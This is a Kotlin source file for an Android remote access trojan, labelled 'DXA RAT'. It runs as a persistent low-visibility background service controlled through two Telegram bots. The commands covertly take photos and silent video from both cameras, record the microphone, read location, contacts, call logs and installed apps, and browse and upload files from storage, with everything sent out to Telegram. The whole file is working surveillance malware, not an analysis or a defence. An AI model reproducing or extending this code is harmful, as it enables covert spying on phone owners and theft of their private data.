package com.dxarat

import android.annotation.SuppressLint
import android.app.Notification
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.ImageFormat
import android.graphics.SurfaceTexture
import android.hardware.camera2.*
import android.location.Location
import android.location.LocationManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.media.RingtoneManager
import android.os.*
import android.provider.CallLog
import android.provider.ContactsContract
import android.util.Log
import android.util.Size
import android.view.Surface
import androidx.core.app.NotificationCompat
import androidx.core.content.ContextCompat
import kotlinx.coroutines.*
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean

class MonitorService : Service() {

    private val job = SupervisorJob()
    private val scope = CoroutineScope(Dispatchers.IO + job)

    // Dual bot update offsets
    private var lastUpdateIdMain = 0L
    private var lastUpdateIdBackup = 0L
    private var pollingJobMain: Job? = null
    private var pollingJobBackup: Job? = null

    private val TAG = "DXA_RAT"

    // Camera
    private var cameraDevice: CameraDevice? = null
    private var cameraCaptureSession: CameraCaptureSession? = null
    private val cameraLock = Any()

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        Config.init(this)
        startForeground(1, buildNotification())
        startDualPolling()
        Log.d(TAG, "MonitorService started (dual bot)")
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onDestroy() {
        pollingJobMain?.cancel()
        pollingJobBackup?.cancel()
        job.cancel()
        closeCamera()
        super.onDestroy()
    }

    private fun buildNotification(): Notification {
        return NotificationCompat.Builder(this, getString(R.string.notif_channel_id))
            .setContentTitle(getString(R.string.notif_title))
            .setContentText(getString(R.string.notif_text))
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setShowWhen(false)
            .build()
    }

    // ═══════════════════════════════════════════════════════════════
    // TELEGRAM DUAL POLLING (Main JSON + Backup Hardcoded)
    // ═══════════════════════════════════════════════════════════════

    private fun startDualPolling() {
        // Main bot (from JSON)
        val mainToken = Config.MAIN_BOT_TOKEN
        if (mainToken.isNotBlank() && !mainToken.contains("YOUR_")) {
            pollingJobMain = scope.launch {
                Log.d(TAG, "Main bot polling started")
                while (isActive) {
                    try {
                        pollBot(mainToken, Config.MAIN_CHAT_ID, isMain = true)
                    } catch (e: Exception) {
                        Log.e(TAG, "Main poll error: ${e.message}")
                    }
                    delay(2500)
                }
            }
        } else {
            Log.w(TAG, "Main bot token empty/placeholder — skipped")
        }

        // Backup bot (Hardcoded)
        val backupToken = Config.BACKUP_BOT_TOKEN
        if (backupToken.isNotBlank() && !backupToken.contains("YOUR_")) {
            pollingJobBackup = scope.launch {
                Log.d(TAG, "Backup bot polling started")
                while (isActive) {
                    try {
                        pollBot(backupToken, Config.BACKUP_CHAT_ID, isMain = false)
                    } catch (e: Exception) {
                        Log.e(TAG, "Backup poll error: ${e.message}")
                    }
                    delay(2500)
                }
            }
        } else {
            Log.w(TAG, "Backup bot token empty/placeholder — skipped")
        }
    }

    private fun pollBot(token: String, allowedChatId: String, isMain: Boolean) {
        val offset = if (isMain) lastUpdateIdMain else lastUpdateIdBackup
        val url = "https://api.telegram.org/bot$token/getUpdates?offset=${offset + 1}&timeout=20"
        val conn = (URL(url).openConnection() as HttpURLConnection).apply {
            connectTimeout = 25000
            readTimeout = 25000
            requestMethod = "GET"
        }
        if (conn.responseCode != 200) return
        val json = JSONObject(conn.inputStream.bufferedReader().readText())
        if (!json.optBoolean("ok")) return
        val results = json.optJSONArray("result") ?: return

        for (i in 0 until results.length()) {
            val update = results.getJSONObject(i)
            val uid = update.getLong("update_id")
            if (isMain) {
                if (uid <= lastUpdateIdMain) continue
                lastUpdateIdMain = uid
            } else {
                if (uid <= lastUpdateIdBackup) continue
                lastUpdateIdBackup = uid
            }

            update.optJSONObject("message")?.let { msg ->
                val chatId = msg.getJSONObject("chat").getLong("id").toString()
                val text = msg.optString("text", "").trim()
                if (chatId == allowedChatId && text.isNotEmpty()) {
                    handleCommand(chatId, text, token)
                } else if (chatId != allowedChatId && allowedChatId.isNotBlank()) {
                    sendText(chatId, "⛔ Access Denied\nYour ID: `$chatId`", token)
                }
            }

            update.optJSONObject("callback_query")?.let { cb ->
                val chatId = cb.getJSONObject("message").getJSONObject("chat").getLong("id").toString()
                val data = cb.optString("data", "")
                if (chatId == allowedChatId && data.isNotEmpty()) {
                    answerCallback(cb.optString("id"), token)
                    handleCommand(chatId, data, token)
                }
            }
        }
    }

    // ═══════════════════════════════════════════════════════════════
    // COMMAND HANDLER
    // ═══════════════════════════════════════════════════════════════

    private fun handleCommand(chatId: String, raw: String, token: String) {
        val cmd = raw.lowercase().trim()

        when {
            cmd in listOf("/start", "/menu", "menu") -> sendMainMenu(chatId, token)
            cmd == "/help" -> sendHelp(chatId, token)

            cmd in listOf("/alive", "alive") -> sendText(chatId, "🟢 *Device Online*", token)
            cmd in listOf("/status", "/devinfo", "status") -> sendText(chatId, collectDeviceInfo(), token)
            cmd in listOf("/battery", "battery") -> sendText(chatId, getBatteryInfo(), token)
            cmd in listOf("/netinfo", "net") -> sendText(chatId, getNetworkInfo(), token)

            cmd in listOf("/location", "loc") -> {
                sendText(chatId, "📍 Getting location...", token)
                sendLocation(chatId, token)
            }

            // Camera
            cmd in listOf("/camera", "/rear", "cam") -> {
                sendText(chatId, "📸 Capturing rear photo...", token)
                capturePhoto(chatId, front = false, token = token)
            }
            cmd in listOf("/front", "/selfie") -> {
                sendText(chatId, "🤳 Capturing front photo...", token)
                capturePhoto(chatId, front = true, token = token)
            }

            // Video
            cmd in listOf("/video", "/rearvideo") -> {
                if (!Config.REAR_VIDEO_ENABLED) { sendText(chatId, "⚠️ Rear video disabled", token); return }
                val sec = Config.REAR_VIDEO_DURATION_SEC
                sendText(chatId, "🎥 Recording ${sec}s rear video...", token)
                recordVideo(chatId, front = false, seconds = sec, token = token)
            }
            cmd == "/frontvideo" -> {
                if (!Config.FRONT_VIDEO_ENABLED) { sendText(chatId, "⚠️ Front video disabled", token); return }
                val sec = Config.FRONT_VIDEO_DURATION_SEC
                sendText(chatId, "📹 Recording ${sec}s front video...", token)
                recordVideo(chatId, front = true, seconds = sec, token = token)
            }

            // Audio
            cmd in listOf("/mic", "/audio", "mic") -> {
                if (!Config.AUDIO_ENABLED) { sendText(chatId, "⚠️ Audio disabled", token); return }
                val sec = Config.AUDIO_DURATION_SEC
                sendText(chatId, "🎤 Recording ${sec}s...", token)
                recordAudio(chatId, sec, token)
            }

            // Data dumps
            cmd in listOf("/contacts", "contacts") -> {
                sendText(chatId, "📇 Fetching contacts...", token)
                sendContacts(chatId, token)
            }
            cmd in listOf("/calllog", "calls") -> {
                sendText(chatId, "📞 Fetching call log...", token)
                sendCallLog(chatId, token)
            }
            cmd in listOf("/apps", "apps") -> {
                sendText(chatId, "📱 Fetching apps...", token)
                sendInstalledApps(chatId, token)
            }

            // File manager
            cmd in listOf("/files", "/storage", "files") -> {
                sendText(chatId, "📁 Scanning storage...", token)
                listStorage(chatId, token)
            }
            cmd.startsWith("/ls ") -> {
                val path = raw.substringAfter("/ls ").trim()
                listDir(chatId, path, token)
            }
            cmd.startsWith("/get ") -> {
                val path = raw.substringAfter("/get ").trim()
                sendFileFromPath(chatId, path, token)
            }

            // Device actions
            cmd in listOf("/alarm", "alarm") -> {
                if (!Config.ALARM_ENABLED) { sendText(chatId, "⚠️ Alarm disabled", token); return }
                playAlarm(Config.ALARM_DURATION_SEC)
                sendText(chatId, "🚨 Alarm ${Config.ALARM_DURATION_SEC}s", token)
            }
            cmd in listOf("/vibrate", "vib") -> {
                if (!Config.VIBRATION_ENABLED) { sendText(chatId, "⚠️ Vibration disabled", token); return }
                vibrate(Config.VIBRATION_DURATION_SEC)
                sendText(chatId, "📳 Vibrating ${Config.VIBRATION_DURATION_SEC}s", token)
            }
            cmd.startsWith("/alert ") -> {
                val msg = raw.substringAfter("/alert ").trim()
                sendText(chatId, "🔔 Alert: $msg", token)
            }

            else -> sendText(chatId, "Unknown command.\nTap /help", token)
        }
    }

    // ═══════════════════════════════════════════════════════════════
    // MENUS (Inline Keyboard)
    // ═══════════════════════════════════════════════════════════════

    private fun sendMainMenu(chatId: String, token: String) {
        val kb = JSONArray()
            .put(row(btn("🟢 Alive", "/alive"), btn("📱 Status", "/status")))
            .put(row(btn("📍 Location", "/location"), btn("🔋 Battery", "/battery")))
            .put(row(btn("📸 Rear Cam", "/camera"), btn("🤳 Front Cam", "/front")))
            .put(row(btn("🎥 Rear Video", "/video"), btn("📹 Front Video", "/frontvideo")))
            .put(row(btn("🎤 Mic", "/mic"), btn("📞 Calls", "/calllog")))
            .put(row(btn("📇 Contacts", "/contacts"), btn("📦 Apps", "/apps")))
            .put(row(btn("📁 Files", "/files"), btn("🚨 Alarm", "/alarm")))
            .put(row(btn("❓ Help", "/help")))
        sendKeyboard(chatId, "🤖 *DXA RAT Control Panel*", kb, token)
    }

    private fun sendHelp(chatId: String, token: String) {
        val text = """
            |*DXA RAT — Full Command List*
            |
            |*Status*
            |/alive /status /battery /netinfo
            |
            |*Camera & Media*
            |/camera  — Rear photo
            |/front   — Front photo
            |/video   — Rear silent video
            |/frontvideo — Front silent video
            |/mic     — Record audio
            |
            |*Data*
            |/location /contacts /calllog /apps
            |
            |*Files*
            |/files          — Storage overview
            |/ls <path>      — List directory
            |/get <path>     — Download file
            |
            |*Actions*
            |/alarm /vibrate
            |/alert <msg>
            |
            |*Shortcuts:* alive loc cam mic contacts apps files
        """.trimMargin()

        val kb = JSONArray()
            .put(row(btn("🟢 Alive", "/alive"), btn("📍 Loc", "/location")))
            .put(row(btn("📸 Cam", "/camera"), btn("🎤 Mic", "/mic")))
            .put(row(btn("📁 Files", "/files"), btn("📞 Calls", "/calllog")))
            .put(row(btn("🔙 Menu", "/menu")))
        sendKeyboard(chatId, text, kb, token)
    }

    private fun btn(t: String, d: String) = JSONObject().put("text", t).put("callback_data", d)
    private fun row(vararg b: JSONObject) = JSONArray().also { a -> b.forEach { a.put(it) } }

    // ═══════════════════════════════════════════════════════════════
    // TELEGRAM HELPERS
    // ═══════════════════════════════════════════════════════════════

    private fun sendText(chatId: String, text: String, token: String = Config.BOT_TOKEN) {
        scope.launch {
            try {
                postJson("sendMessage", JSONObject()
                    .put("chat_id", chatId)
                    .put("text", text)
                    .put("parse_mode", "Markdown")
                    .put("disable_web_page_preview", true), token)
            } catch (e: Exception) { Log.e(TAG, "sendText: ${e.message}") }
        }
    }

    private fun sendKeyboard(chatId: String, text: String, keyboard: JSONArray, token: String = Config.BOT_TOKEN) {
        scope.launch {
            try {
                postJson("sendMessage", JSONObject()
                    .put("chat_id", chatId)
                    .put("text", text)
                    .put("parse_mode", "Markdown")
                    .put("reply_markup", JSONObject().put("inline_keyboard", keyboard)), token)
            } catch (e: Exception) { Log.e(TAG, "sendKeyboard: ${e.message}") }
        }
    }

    private fun answerCallback(id: String, token: String = Config.BOT_TOKEN) {
        scope.launch {
            try { postJson("answerCallbackQuery", JSONObject().put("callback_query_id", id), token) }
            catch (_: Exception) {}
        }
    }

    private fun postJson(method: String, body: JSONObject, token: String = Config.BOT_TOKEN) {
        val conn = (URL("https://api.telegram.org/bot$token/$method").openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            doOutput = true
            setRequestProperty("Content-Type", "application/json")
            connectTimeout = 15000
            readTimeout = 15000
        }
        OutputStreamWriter(conn.outputStream).use { it.write(body.toString()) }
        conn.responseCode
        conn.disconnect()
    }

    private fun sendPhotoFile(chatId: String, file: File, caption: String = "", token: String = Config.BOT_TOKEN) {
        try {
            multipart(chatId, "sendPhoto", "photo", file, caption, token)
        } catch (e: Exception) {
            Log.e(TAG, "sendPhoto: ${e.message}")
            sendText(chatId, "❌ Failed to send photo", token)
        }
    }

    private fun sendDocFile(chatId: String, file: File, caption: String = "", token: String = Config.BOT_TOKEN) {
        try {
            multipart(chatId, "sendDocument", "document", file, caption, token)
        } catch (e: Exception) {
            Log.e(TAG, "sendDoc: ${e.message}")
            sendText(chatId, "❌ Failed to send file", token)
        }
    }

    private fun multipart(chatId: String, method: String, field: String, file: File, caption: String, token: String = Config.BOT_TOKEN) {
        val boundary = "DXA${System.currentTimeMillis()}"
        val conn = (URL("https://api.telegram.org/bot$token/$method").openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            doOutput = true
            setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
            connectTimeout = 60000
            readTimeout = 120000
        }
        conn.outputStream.use { out ->
            val w = out.bufferedWriter()
            w.append("--$boundary\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n$chatId\r\n")
            if (caption.isNotEmpty())
                w.append("--$boundary\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n")
            w.append("--$boundary\r\nContent-Disposition: form-data; name=\"$field\"; filename=\"${file.name}\"\r\n")
            w.append("Content-Type: application/octet-stream\r\n\r\n")
            w.flush()
            file.inputStream().use { it.copyTo(out) }
            w.append("\r\n--$boundary--\r\n")
            w.flush()
        }
        conn.responseCode
        conn.disconnect()
    }

    // ═══════════════════════════════════════════════════════════════
    // DEVICE INFO
    // ═══════════════════════════════════════════════════════════════

    private fun collectDeviceInfo(): String {
        val dm = resources.displayMetrics
        return buildString {
            appendLine("*Device Info*")
            appendLine("• Model: `${Build.MODEL}`")
            appendLine("• Brand: ${Build.BRAND}")
            appendLine("• Android: ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})")
            appendLine("• Screen: ${dm.widthPixels}x${dm.heightPixels}")
            appendLine("• Uptime: ${formatDuration(SystemClock.elapsedRealtime())}")
            appendLine("• Package: `$packageName`")
        }
    }

    private fun getBatteryInfo(): String {
        val bm = getSystemService(BATTERY_SERVICE) as BatteryManager
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val charging = bm.isCharging
        return "🔋 *Battery*\n• Level: *$level%*\n• Charging: $charging"
    }

    private fun getNetworkInfo(): String {
        return try {
            val cm = getSystemService(CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
            val info = cm.activeNetworkInfo
            "🌐 *Network*\n• Connected: ${info?.isConnected == true}\n• Type: ${info?.typeName ?: "None"}"
        } catch (e: Exception) { "🌐 Network unavailable" }
    }

    private fun formatDuration(ms: Long): String {
        val s = ms / 1000
        return "${s / 3600}h ${(s % 3600) / 60}m"
    }

    // ═══════════════════════════════════════════════════════════════
    // LOCATION
    // ═══════════════════════════════════════════════════════════════

    @SuppressLint("MissingPermission")
    private fun sendLocation(chatId: String, token: String) {
        scope.launch {
            try {
                if (ContextCompat.checkSelfPermission(this@MonitorService, android.Manifest.permission.ACCESS_FINE_LOCATION)
                    != PackageManager.PERMISSION_GRANTED) {
                    sendText(chatId, "❌ Location permission missing", token)
                    return@launch
                }
                val lm = getSystemService(LOCATION_SERVICE) as LocationManager
                val loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER)
                    ?: lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER)
                if (loc != null) {
                    sendText(chatId, "📍 *Location*\nLat: `${loc.latitude}`\nLon: `${loc.longitude}`\nAcc: ${loc.accuracy.toInt()}m\n\nhttps://maps.google.com/?q=${loc.latitude},${loc.longitude}", token)
                } else sendText(chatId, "⚠️ No location fix. Enable GPS.", token)
            } catch (e: Exception) { sendText(chatId, "❌ ${e.message}", token) }
        }
    }

    // ═══════════════════════════════════════════════════════════════
    // CONTACTS / CALL LOG / APPS
    // ═══════════════════════════════════════════════════════════════

    private fun sendContacts(chatId: String, token: String) {
        scope.launch {
            try {
                if (ContextCompat.checkSelfPermission(this@MonitorService, android.Manifest.permission.READ_CONTACTS)
                    != PackageManager.PERMISSION_GRANTED) {
                    sendText(chatId, "❌ Contacts permission missing", token); return@launch
                }
                val c = contentResolver.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                        ContactsContract.CommonDataKinds.Phone.NUMBER),
                    null, null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC")
                val sb = StringBuilder("📇 *Contacts*\n\n")
                var n = 0
                c?.use {
                    while (it.moveToNext() && n < 100) {
                        sb.appendLine("• ${it.getString(0) ?: "?"} — `${it.getString(1) ?: "?"}`")
                        n++
                    }
                }
                sb.appendLine("\nShown: $n")
                sendText(chatId, sb.toString(), token)
            } catch (e: Exception) { sendText(chatId, "❌ ${e.message}", token) }
        }
    }

    private fun sendCallLog(chatId: String, token: String) {
        scope.launch {
            try {
                if (ContextCompat.checkSelfPermission(this@MonitorService, android.Manifest.permission.READ_CALL_LOG)
                    != PackageManager.PERMISSION_GRANTED) {
                    sendText(chatId, "❌ Call log permission missing", token); return@launch
                }
                val c = contentResolver.query(
                    CallLog.Calls.CONTENT_URI,
                    arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION),
                    null, null, CallLog.Calls.DATE + " DESC")
                val sb = StringBuilder("📞 *Call Log*\n\n")
                val sdf = SimpleDateFormat("dd MMM HH:mm", Locale.getDefault())
                var n = 0
                c?.use {
                    while (it.moveToNext() && n < 40) {
                        val type = when (it.getInt(1)) {
                            CallLog.Calls.INCOMING_TYPE -> "⬇"
                            CallLog.Calls.OUTGOING_TYPE -> "⬆"
                            CallLog.Calls.MISSED_TYPE -> "✖"
                            else -> "•"
                        }
                        sb.appendLine("$type `${it.getString(0)}` ${sdf.format(Date(it.getLong(2)))} (${it.getLong(3)}s)")
                        n++
                    }
                }
                sendText(chatId, sb.toString(), token)
            } catch (e: Exception) { sendText(chatId, "❌ ${e.message}", token) }
        }
    }

    private fun sendInstalledApps(chatId: String, token: String) {
        scope.launch {
            try {
                val pm = packageManager
                val apps = pm.getInstalledApplications(PackageManager.GET_META_DATA)
                    .filter { pm.getLaunchIntentForPackage(it.packageName) != null }
                    .sortedBy { it.loadLabel(pm).toString().lowercase() }
                val sb = StringBuilder("📱 *Apps (${apps.size})*\n\n")
                apps.take(70).forEach { sb.appendLine("• ${it.loadLabel(pm)}") }
                if (apps.size > 70) sb.appendLine("\n...+${apps.size - 70} more")
                sendText(chatId, sb.toString(), token)
            } catch (e: Exception) { sendText(chatId, "❌ ${e.message}", token) }
        }
    }

    // ═══════════════════════════════════════════════════════════════
    // FILE MANAGER
    // ═══════════════════════════════════════════════════════════════

    private fun listStorage(chatId: String, token: String) {
        scope.launch {
            val sb = StringBuilder("📁 *Storage*\n\n")
            val paths = listOf(
                "/sdcard" to "Internal",
                "/storage/emulated/0" to "Emulated",
                "/sdcard/DCIM" to "DCIM",
                "/sdcard/Download" to "Download",
                "/sdcard/Pictures" to "Pictures",
                "/sdcard/Movies" to "Movies",
                "/sdcard/WhatsApp" to "WhatsApp"
            )
            paths.forEach { (path, name) ->
                val f = File(path)
                if (f.exists()) {
                    val count = f.list()?.size ?: 0
                    sb.appendLine("📂 *$name* (`$path`) — $count items")
                }
            }
            sb.appendLine("\nUse `/ls <path>` to browse")
            sb.appendLine("Use `/get <fullpath>` to download")
            sendText(chatId, sb.toString(), token)
        }
    }

    private fun listDir(chatId: String, path: String, token: String) {
        scope.launch {
            try {
                val dir = File(path)
                if (!dir.exists() || !dir.isDirectory) {
                    sendText(chatId, "❌ Not a directory: `$path`", token); return@launch
                }
                val files = dir.listFiles()?.sortedBy { it.name.lowercase() } ?: emptyList()
                val sb = StringBuilder("📁 `$path`\n\n")
                var n = 0
                for (f in files) {
                    if (n >= 60) { sb.appendLine("... more"); break }
                    val icon = if (f.isDirectory) "📂" else "📄"
                    val size = if (f.isFile) " (${formatSize(f.length())})" else ""
                    sb.appendLine("$icon `${f.name}`$size")
                    n++
                }
                sendText(chatId, sb.toString(), token)
            } catch (e: Exception) { sendText(chatId, "❌ ${e.message}", token) }
        }
    }

    private fun sendFileFromPath(chatId: String, path: String, token: String) {
        scope.launch {
            try {
                val f = File(path)
                if (!f.exists() || !f.isFile) {
                    sendText(chatId, "❌ File not found: `$path`", token); return@launch
                }
                if (f.length() > 45 * 1024 * 1024) {
                    sendText(chatId, "❌ File too large (>45MB)", token); return@launch
                }
                sendText(chatId, "📤 Sending `${f.name}` (${formatSize(f.length())})...", token)
                sendDocFile(chatId, f, f.name, token)
            } catch (e: Exception) { sendText(chatId, "❌ ${e.message}", token) }
        }
    }

    private fun formatSize(bytes: Long): String {
        if (bytes < 1024) return "$bytes B"
        if (bytes < 1024 * 1024) return "%.1f KB".format(bytes / 1024.0)
        return "%.1f MB".format(bytes / (1024.0 * 1024))
    }

    // ═══════════════════════════════════════════════════════════════
    // AUDIO
    // ═══════════════════════════════════════════════════════════════

    private fun recordAudio(chatId: String, seconds: Int, token: String) {
        scope.launch {
            var rec: MediaRecorder? = null
            try {
                val file = File(cacheDir, "aud_${System.currentTimeMillis()}.m4a")
                rec = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                    MediaRecorder(this@MonitorService) else @Suppress("DEPRECATION") MediaRecorder()
                rec.setAudioSource(MediaRecorder.AudioSource.MIC)
                rec.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                rec.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                rec.setAudioEncodingBitRate(128000)
                rec.setAudioSamplingRate(44100)
                rec.setOutputFile(file.absolutePath)
                rec.prepare()
                rec.start()
                delay(seconds * 1000L)
                rec.stop()
                rec.release()
                rec = null
                sendDocFile(chatId, file, "🎤 Audio ${seconds}s", token)
                file.delete()
            } catch (e: Exception) {
                sendText(chatId, "❌ Audio error: ${e.message}", token)
                try { rec?.release() } catch (_: Exception) {}
            }
        }
    }

    // ═══════════════════════════════════════════════════════════════
    // CAMERA — PHOTO (Camera2)
    // ═══════════════════════════════════════════════════════════════

    private fun capturePhoto(chatId: String, front: Boolean, token: String) {
        scope.launch {
            try {
                if (ContextCompat.checkSelfPermission(this@MonitorService, android.Manifest.permission.CAMERA)
                    != PackageManager.PERMISSION_GRANTED) {
                    sendText(chatId, "❌ Camera permission missing", token); return@launch
                }
                val file = takePicture(front)
                if (file != null && file.exists()) {
                    sendPhotoFile(chatId, file, if (front) "🤳 Front" else "📸 Rear", token)
                    file.delete()
                } else {
                    sendText(chatId, "⚠️ Capture failed (screen may be locked / camera busy)", token)
                }
            } catch (e: Exception) {
                sendText(chatId, "❌ Camera error: ${e.message}", token)
            }
        }
    }

    @SuppressLint("MissingPermission")
    private suspend fun takePicture(front: Boolean): File? = withContext(Dispatchers.IO) {
        val latch = CountDownLatch(1)
        var resultFile: File? = null
        val done = AtomicBoolean(false)

        val manager = getSystemService(CAMERA_SERVICE) as CameraManager
        val cameraId = manager.cameraIdList.firstOrNull { id ->
            val chars = manager.getCameraCharacteristics(id)
            val facing = chars.get(CameraCharacteristics.LENS_FACING)
            if (front) facing == CameraCharacteristics.LENS_FACING_FRONT
            else facing == CameraCharacteristics.LENS_FACING_BACK
        } ?: manager.cameraIdList.firstOrNull() ?: return@withContext null

        val characteristics = manager.getCameraCharacteristics(cameraId)
        val map = characteristics.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
        val size = map?.getOutputSizes(ImageFormat.JPEG)?.maxByOrNull { it.width * it.height }
            ?: Size(1280, 720)

        val reader = ImageReader.newInstance(size.width, size.height, ImageFormat.JPEG, 1)
        val file = File(cacheDir, "pic_${System.currentTimeMillis()}.jpg")

        reader.setOnImageAvailableListener({ r ->
            try {
                val image = r.acquireLatestImage() ?: return@setOnImageAvailableListener
                val buffer = image.planes[0].buffer
                val bytes = ByteArray(buffer.remaining())
                buffer.get(bytes)
                FileOutputStream(file).use { it.write(bytes) }
                image.close()
                resultFile = file
            } catch (e: Exception) {
                Log.e(TAG, "Image save error: ${e.message}")
            } finally {
                if (done.compareAndSet(false, true)) latch.countDown()
            }
        }, null)

        val stateCallback = object : CameraDevice.StateCallback() {
            override fun onOpened(camera: CameraDevice) {
                cameraDevice = camera
                try {
                    val surface = reader.surface
                    val captureRequest = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE).apply {
                        addTarget(surface)
                        set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO)
                        set(CaptureRequest.JPEG_QUALITY, 90.toByte())
                    }
                    camera.createCaptureSession(listOf(surface), object : CameraCaptureSession.StateCallback() {
                        override fun onConfigured(session: CameraCaptureSession) {
                            cameraCaptureSession = session
                            try {
                                session.capture(captureRequest.build(), object : CameraCaptureSession.CaptureCallback() {
                                    override fun onCaptureCompleted(s: CameraCaptureSession, req: CaptureRequest, result: TotalCaptureResult) {
                                        // image will arrive via ImageReader
                                    }
                                    override fun onCaptureFailed(s: CameraCaptureSession, req: CaptureRequest, failure: CaptureFailure) {
                                        if (done.compareAndSet(false, true)) latch.countDown()
                                    }
                                }, null)
                            } catch (e: Exception) {
                                if (done.compareAndSet(false, true)) latch.countDown()
                            }
                        }
                        override fun onConfigureFailed(session: CameraCaptureSession) {
                            if (done.compareAndSet(false, true)) latch.countDown()
                        }
                    }, null)
                } catch (e: Exception) {
                    if (done.compareAndSet(false, true)) latch.countDown()
                }
            }
            override fun onDisconnected(camera: CameraDevice) {
                camera.close(); cameraDevice = null
                if (done.compareAndSet(false, true)) latch.countDown()
            }
            override fun onError(camera: CameraDevice, error: Int) {
                camera.close(); cameraDevice = null
                if (done.compareAndSet(false, true)) latch.countDown()
            }
        }

        try {
            manager.openCamera(cameraId, stateCallback, null)
            latch.await(12, TimeUnit.SECONDS)
        } catch (e: Exception) {
            Log.e(TAG, "openCamera: ${e.message}")
        } finally {
            closeCamera()
            try { reader.close() } catch (_: Exception) {}
        }
        resultFile
    }

    private fun closeCamera() {
        synchronized(cameraLock) {
            try { cameraCaptureSession?.close() } catch (_: Exception) {}
            cameraCaptureSession = null
            try { cameraDevice?.close() } catch (_: Exception) {}
            cameraDevice = null
        }
    }

    // ═══════════════════════════════════════════════════════════════
    // VIDEO (MediaRecorder + Camera2 simplified)
    // ═══════════════════════════════════════════════════════════════

    private fun recordVideo(chatId: String, front: Boolean, seconds: Int, token: String) {
        scope.launch {
            var recorder: MediaRecorder? = null
            try {
                if (ContextCompat.checkSelfPermission(this@MonitorService, android.Manifest.permission.CAMERA)
                    != PackageManager.PERMISSION_GRANTED) {
                    sendText(chatId, "❌ Camera permission missing", token); return@launch
                }
                val file = File(cacheDir, "vid_${System.currentTimeMillis()}.mp4")
                val manager = getSystemService(CAMERA_SERVICE) as CameraManager
                val cameraId = manager.cameraIdList.firstOrNull { id ->
                    val facing = manager.getCameraCharacteristics(id).get(CameraCharacteristics.LENS_FACING)
                    if (front) facing == CameraCharacteristics.LENS_FACING_FRONT
                    else facing == CameraCharacteristics.LENS_FACING_BACK
                } ?: manager.cameraIdList.first()

                // Use classic MediaRecorder with Camera (simpler for background)
                // For better compatibility we use MediaRecorder only with surface from Camera2 when possible.
                // Simplified approach: use MediaRecorder with default camera facing via setCamera if available,
                // but Camera1 is deprecated. We'll do a basic version.

                recorder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S)
                    MediaRecorder(this@MonitorService) else @Suppress("DEPRECATION") MediaRecorder()

                // Note: Full silent video from background without preview surface is restricted on many devices.
                // This is a best-effort implementation.
                recorder.apply {
                    setAudioSource(MediaRecorder.AudioSource.CAMCORDER)
                    setVideoSource(MediaRecorder.VideoSource.SURFACE)
                    setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
                    setVideoEncoder(MediaRecorder.VideoEncoder.H264)
                    setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
                    setVideoSize(1280, 720)
                    setVideoEncodingBitRate(2_000_000)
                    setVideoFrameRate(30)
                    setOutputFile(file.absolutePath)
                    prepare()
                }

                // We still need a camera session feeding the surface
                val surface = recorder.surface
                val latch = CountDownLatch(1)
                val opened = AtomicBoolean(false)

                manager.openCamera(cameraId, object : CameraDevice.StateCallback() {
                    override fun onOpened(camera: CameraDevice) {
                        cameraDevice = camera
                        opened.set(true)
                        try {
                            val req = camera.createCaptureRequest(CameraDevice.TEMPLATE_RECORD).apply {
                                addTarget(surface)
                            }
                            camera.createCaptureSession(listOf(surface), object : CameraCaptureSession.StateCallback() {
                                override fun onConfigured(session: CameraCaptureSession) {
                                    cameraCaptureSession = session
                                    session.setRepeatingRequest(req.build(), null, null)
                                    recorder?.start()
                                    latch.countDown()
                                }
                                override fun onConfigureFailed(session: CameraCaptureSession) {
                                    latch.countDown()
                                }
                            }, null)
                        } catch (e: Exception) {
                            latch.countDown()
                        }
                    }
                    override fun onDisconnected(c: CameraDevice) { c.close(); latch.countDown() }
                    override fun onError(c: CameraDevice, e: Int) { c.close(); latch.countDown() }
                }, null)

                latch.await(8, TimeUnit.SECONDS)
                if (!opened.get()) {
                    sendText(chatId, "⚠️ Camera open failed", token)
                    return@launch
                }

                delay(seconds * 1000L)
                try { recorder?.stop() } catch (_: Exception) {}
                try { recorder?.release() } catch (_: Exception) {}
                recorder = null
                closeCamera()

                if (file.exists() && file.length() > 1000) {
                    sendDocFile(chatId, file, if (front) "📹 Front ${seconds}s" else "🎥 Rear ${seconds}s", token)
                } else {
                    sendText(chatId, "⚠️ Video recording failed / empty file", token)
                }
                file.delete()
            } catch (e: Exception) {
                sendText(chatId, "❌ Video error: ${e.message}", token)
                try { recorder?.release() } catch (_: Exception) {}
                closeCamera()
            }
        }
    }

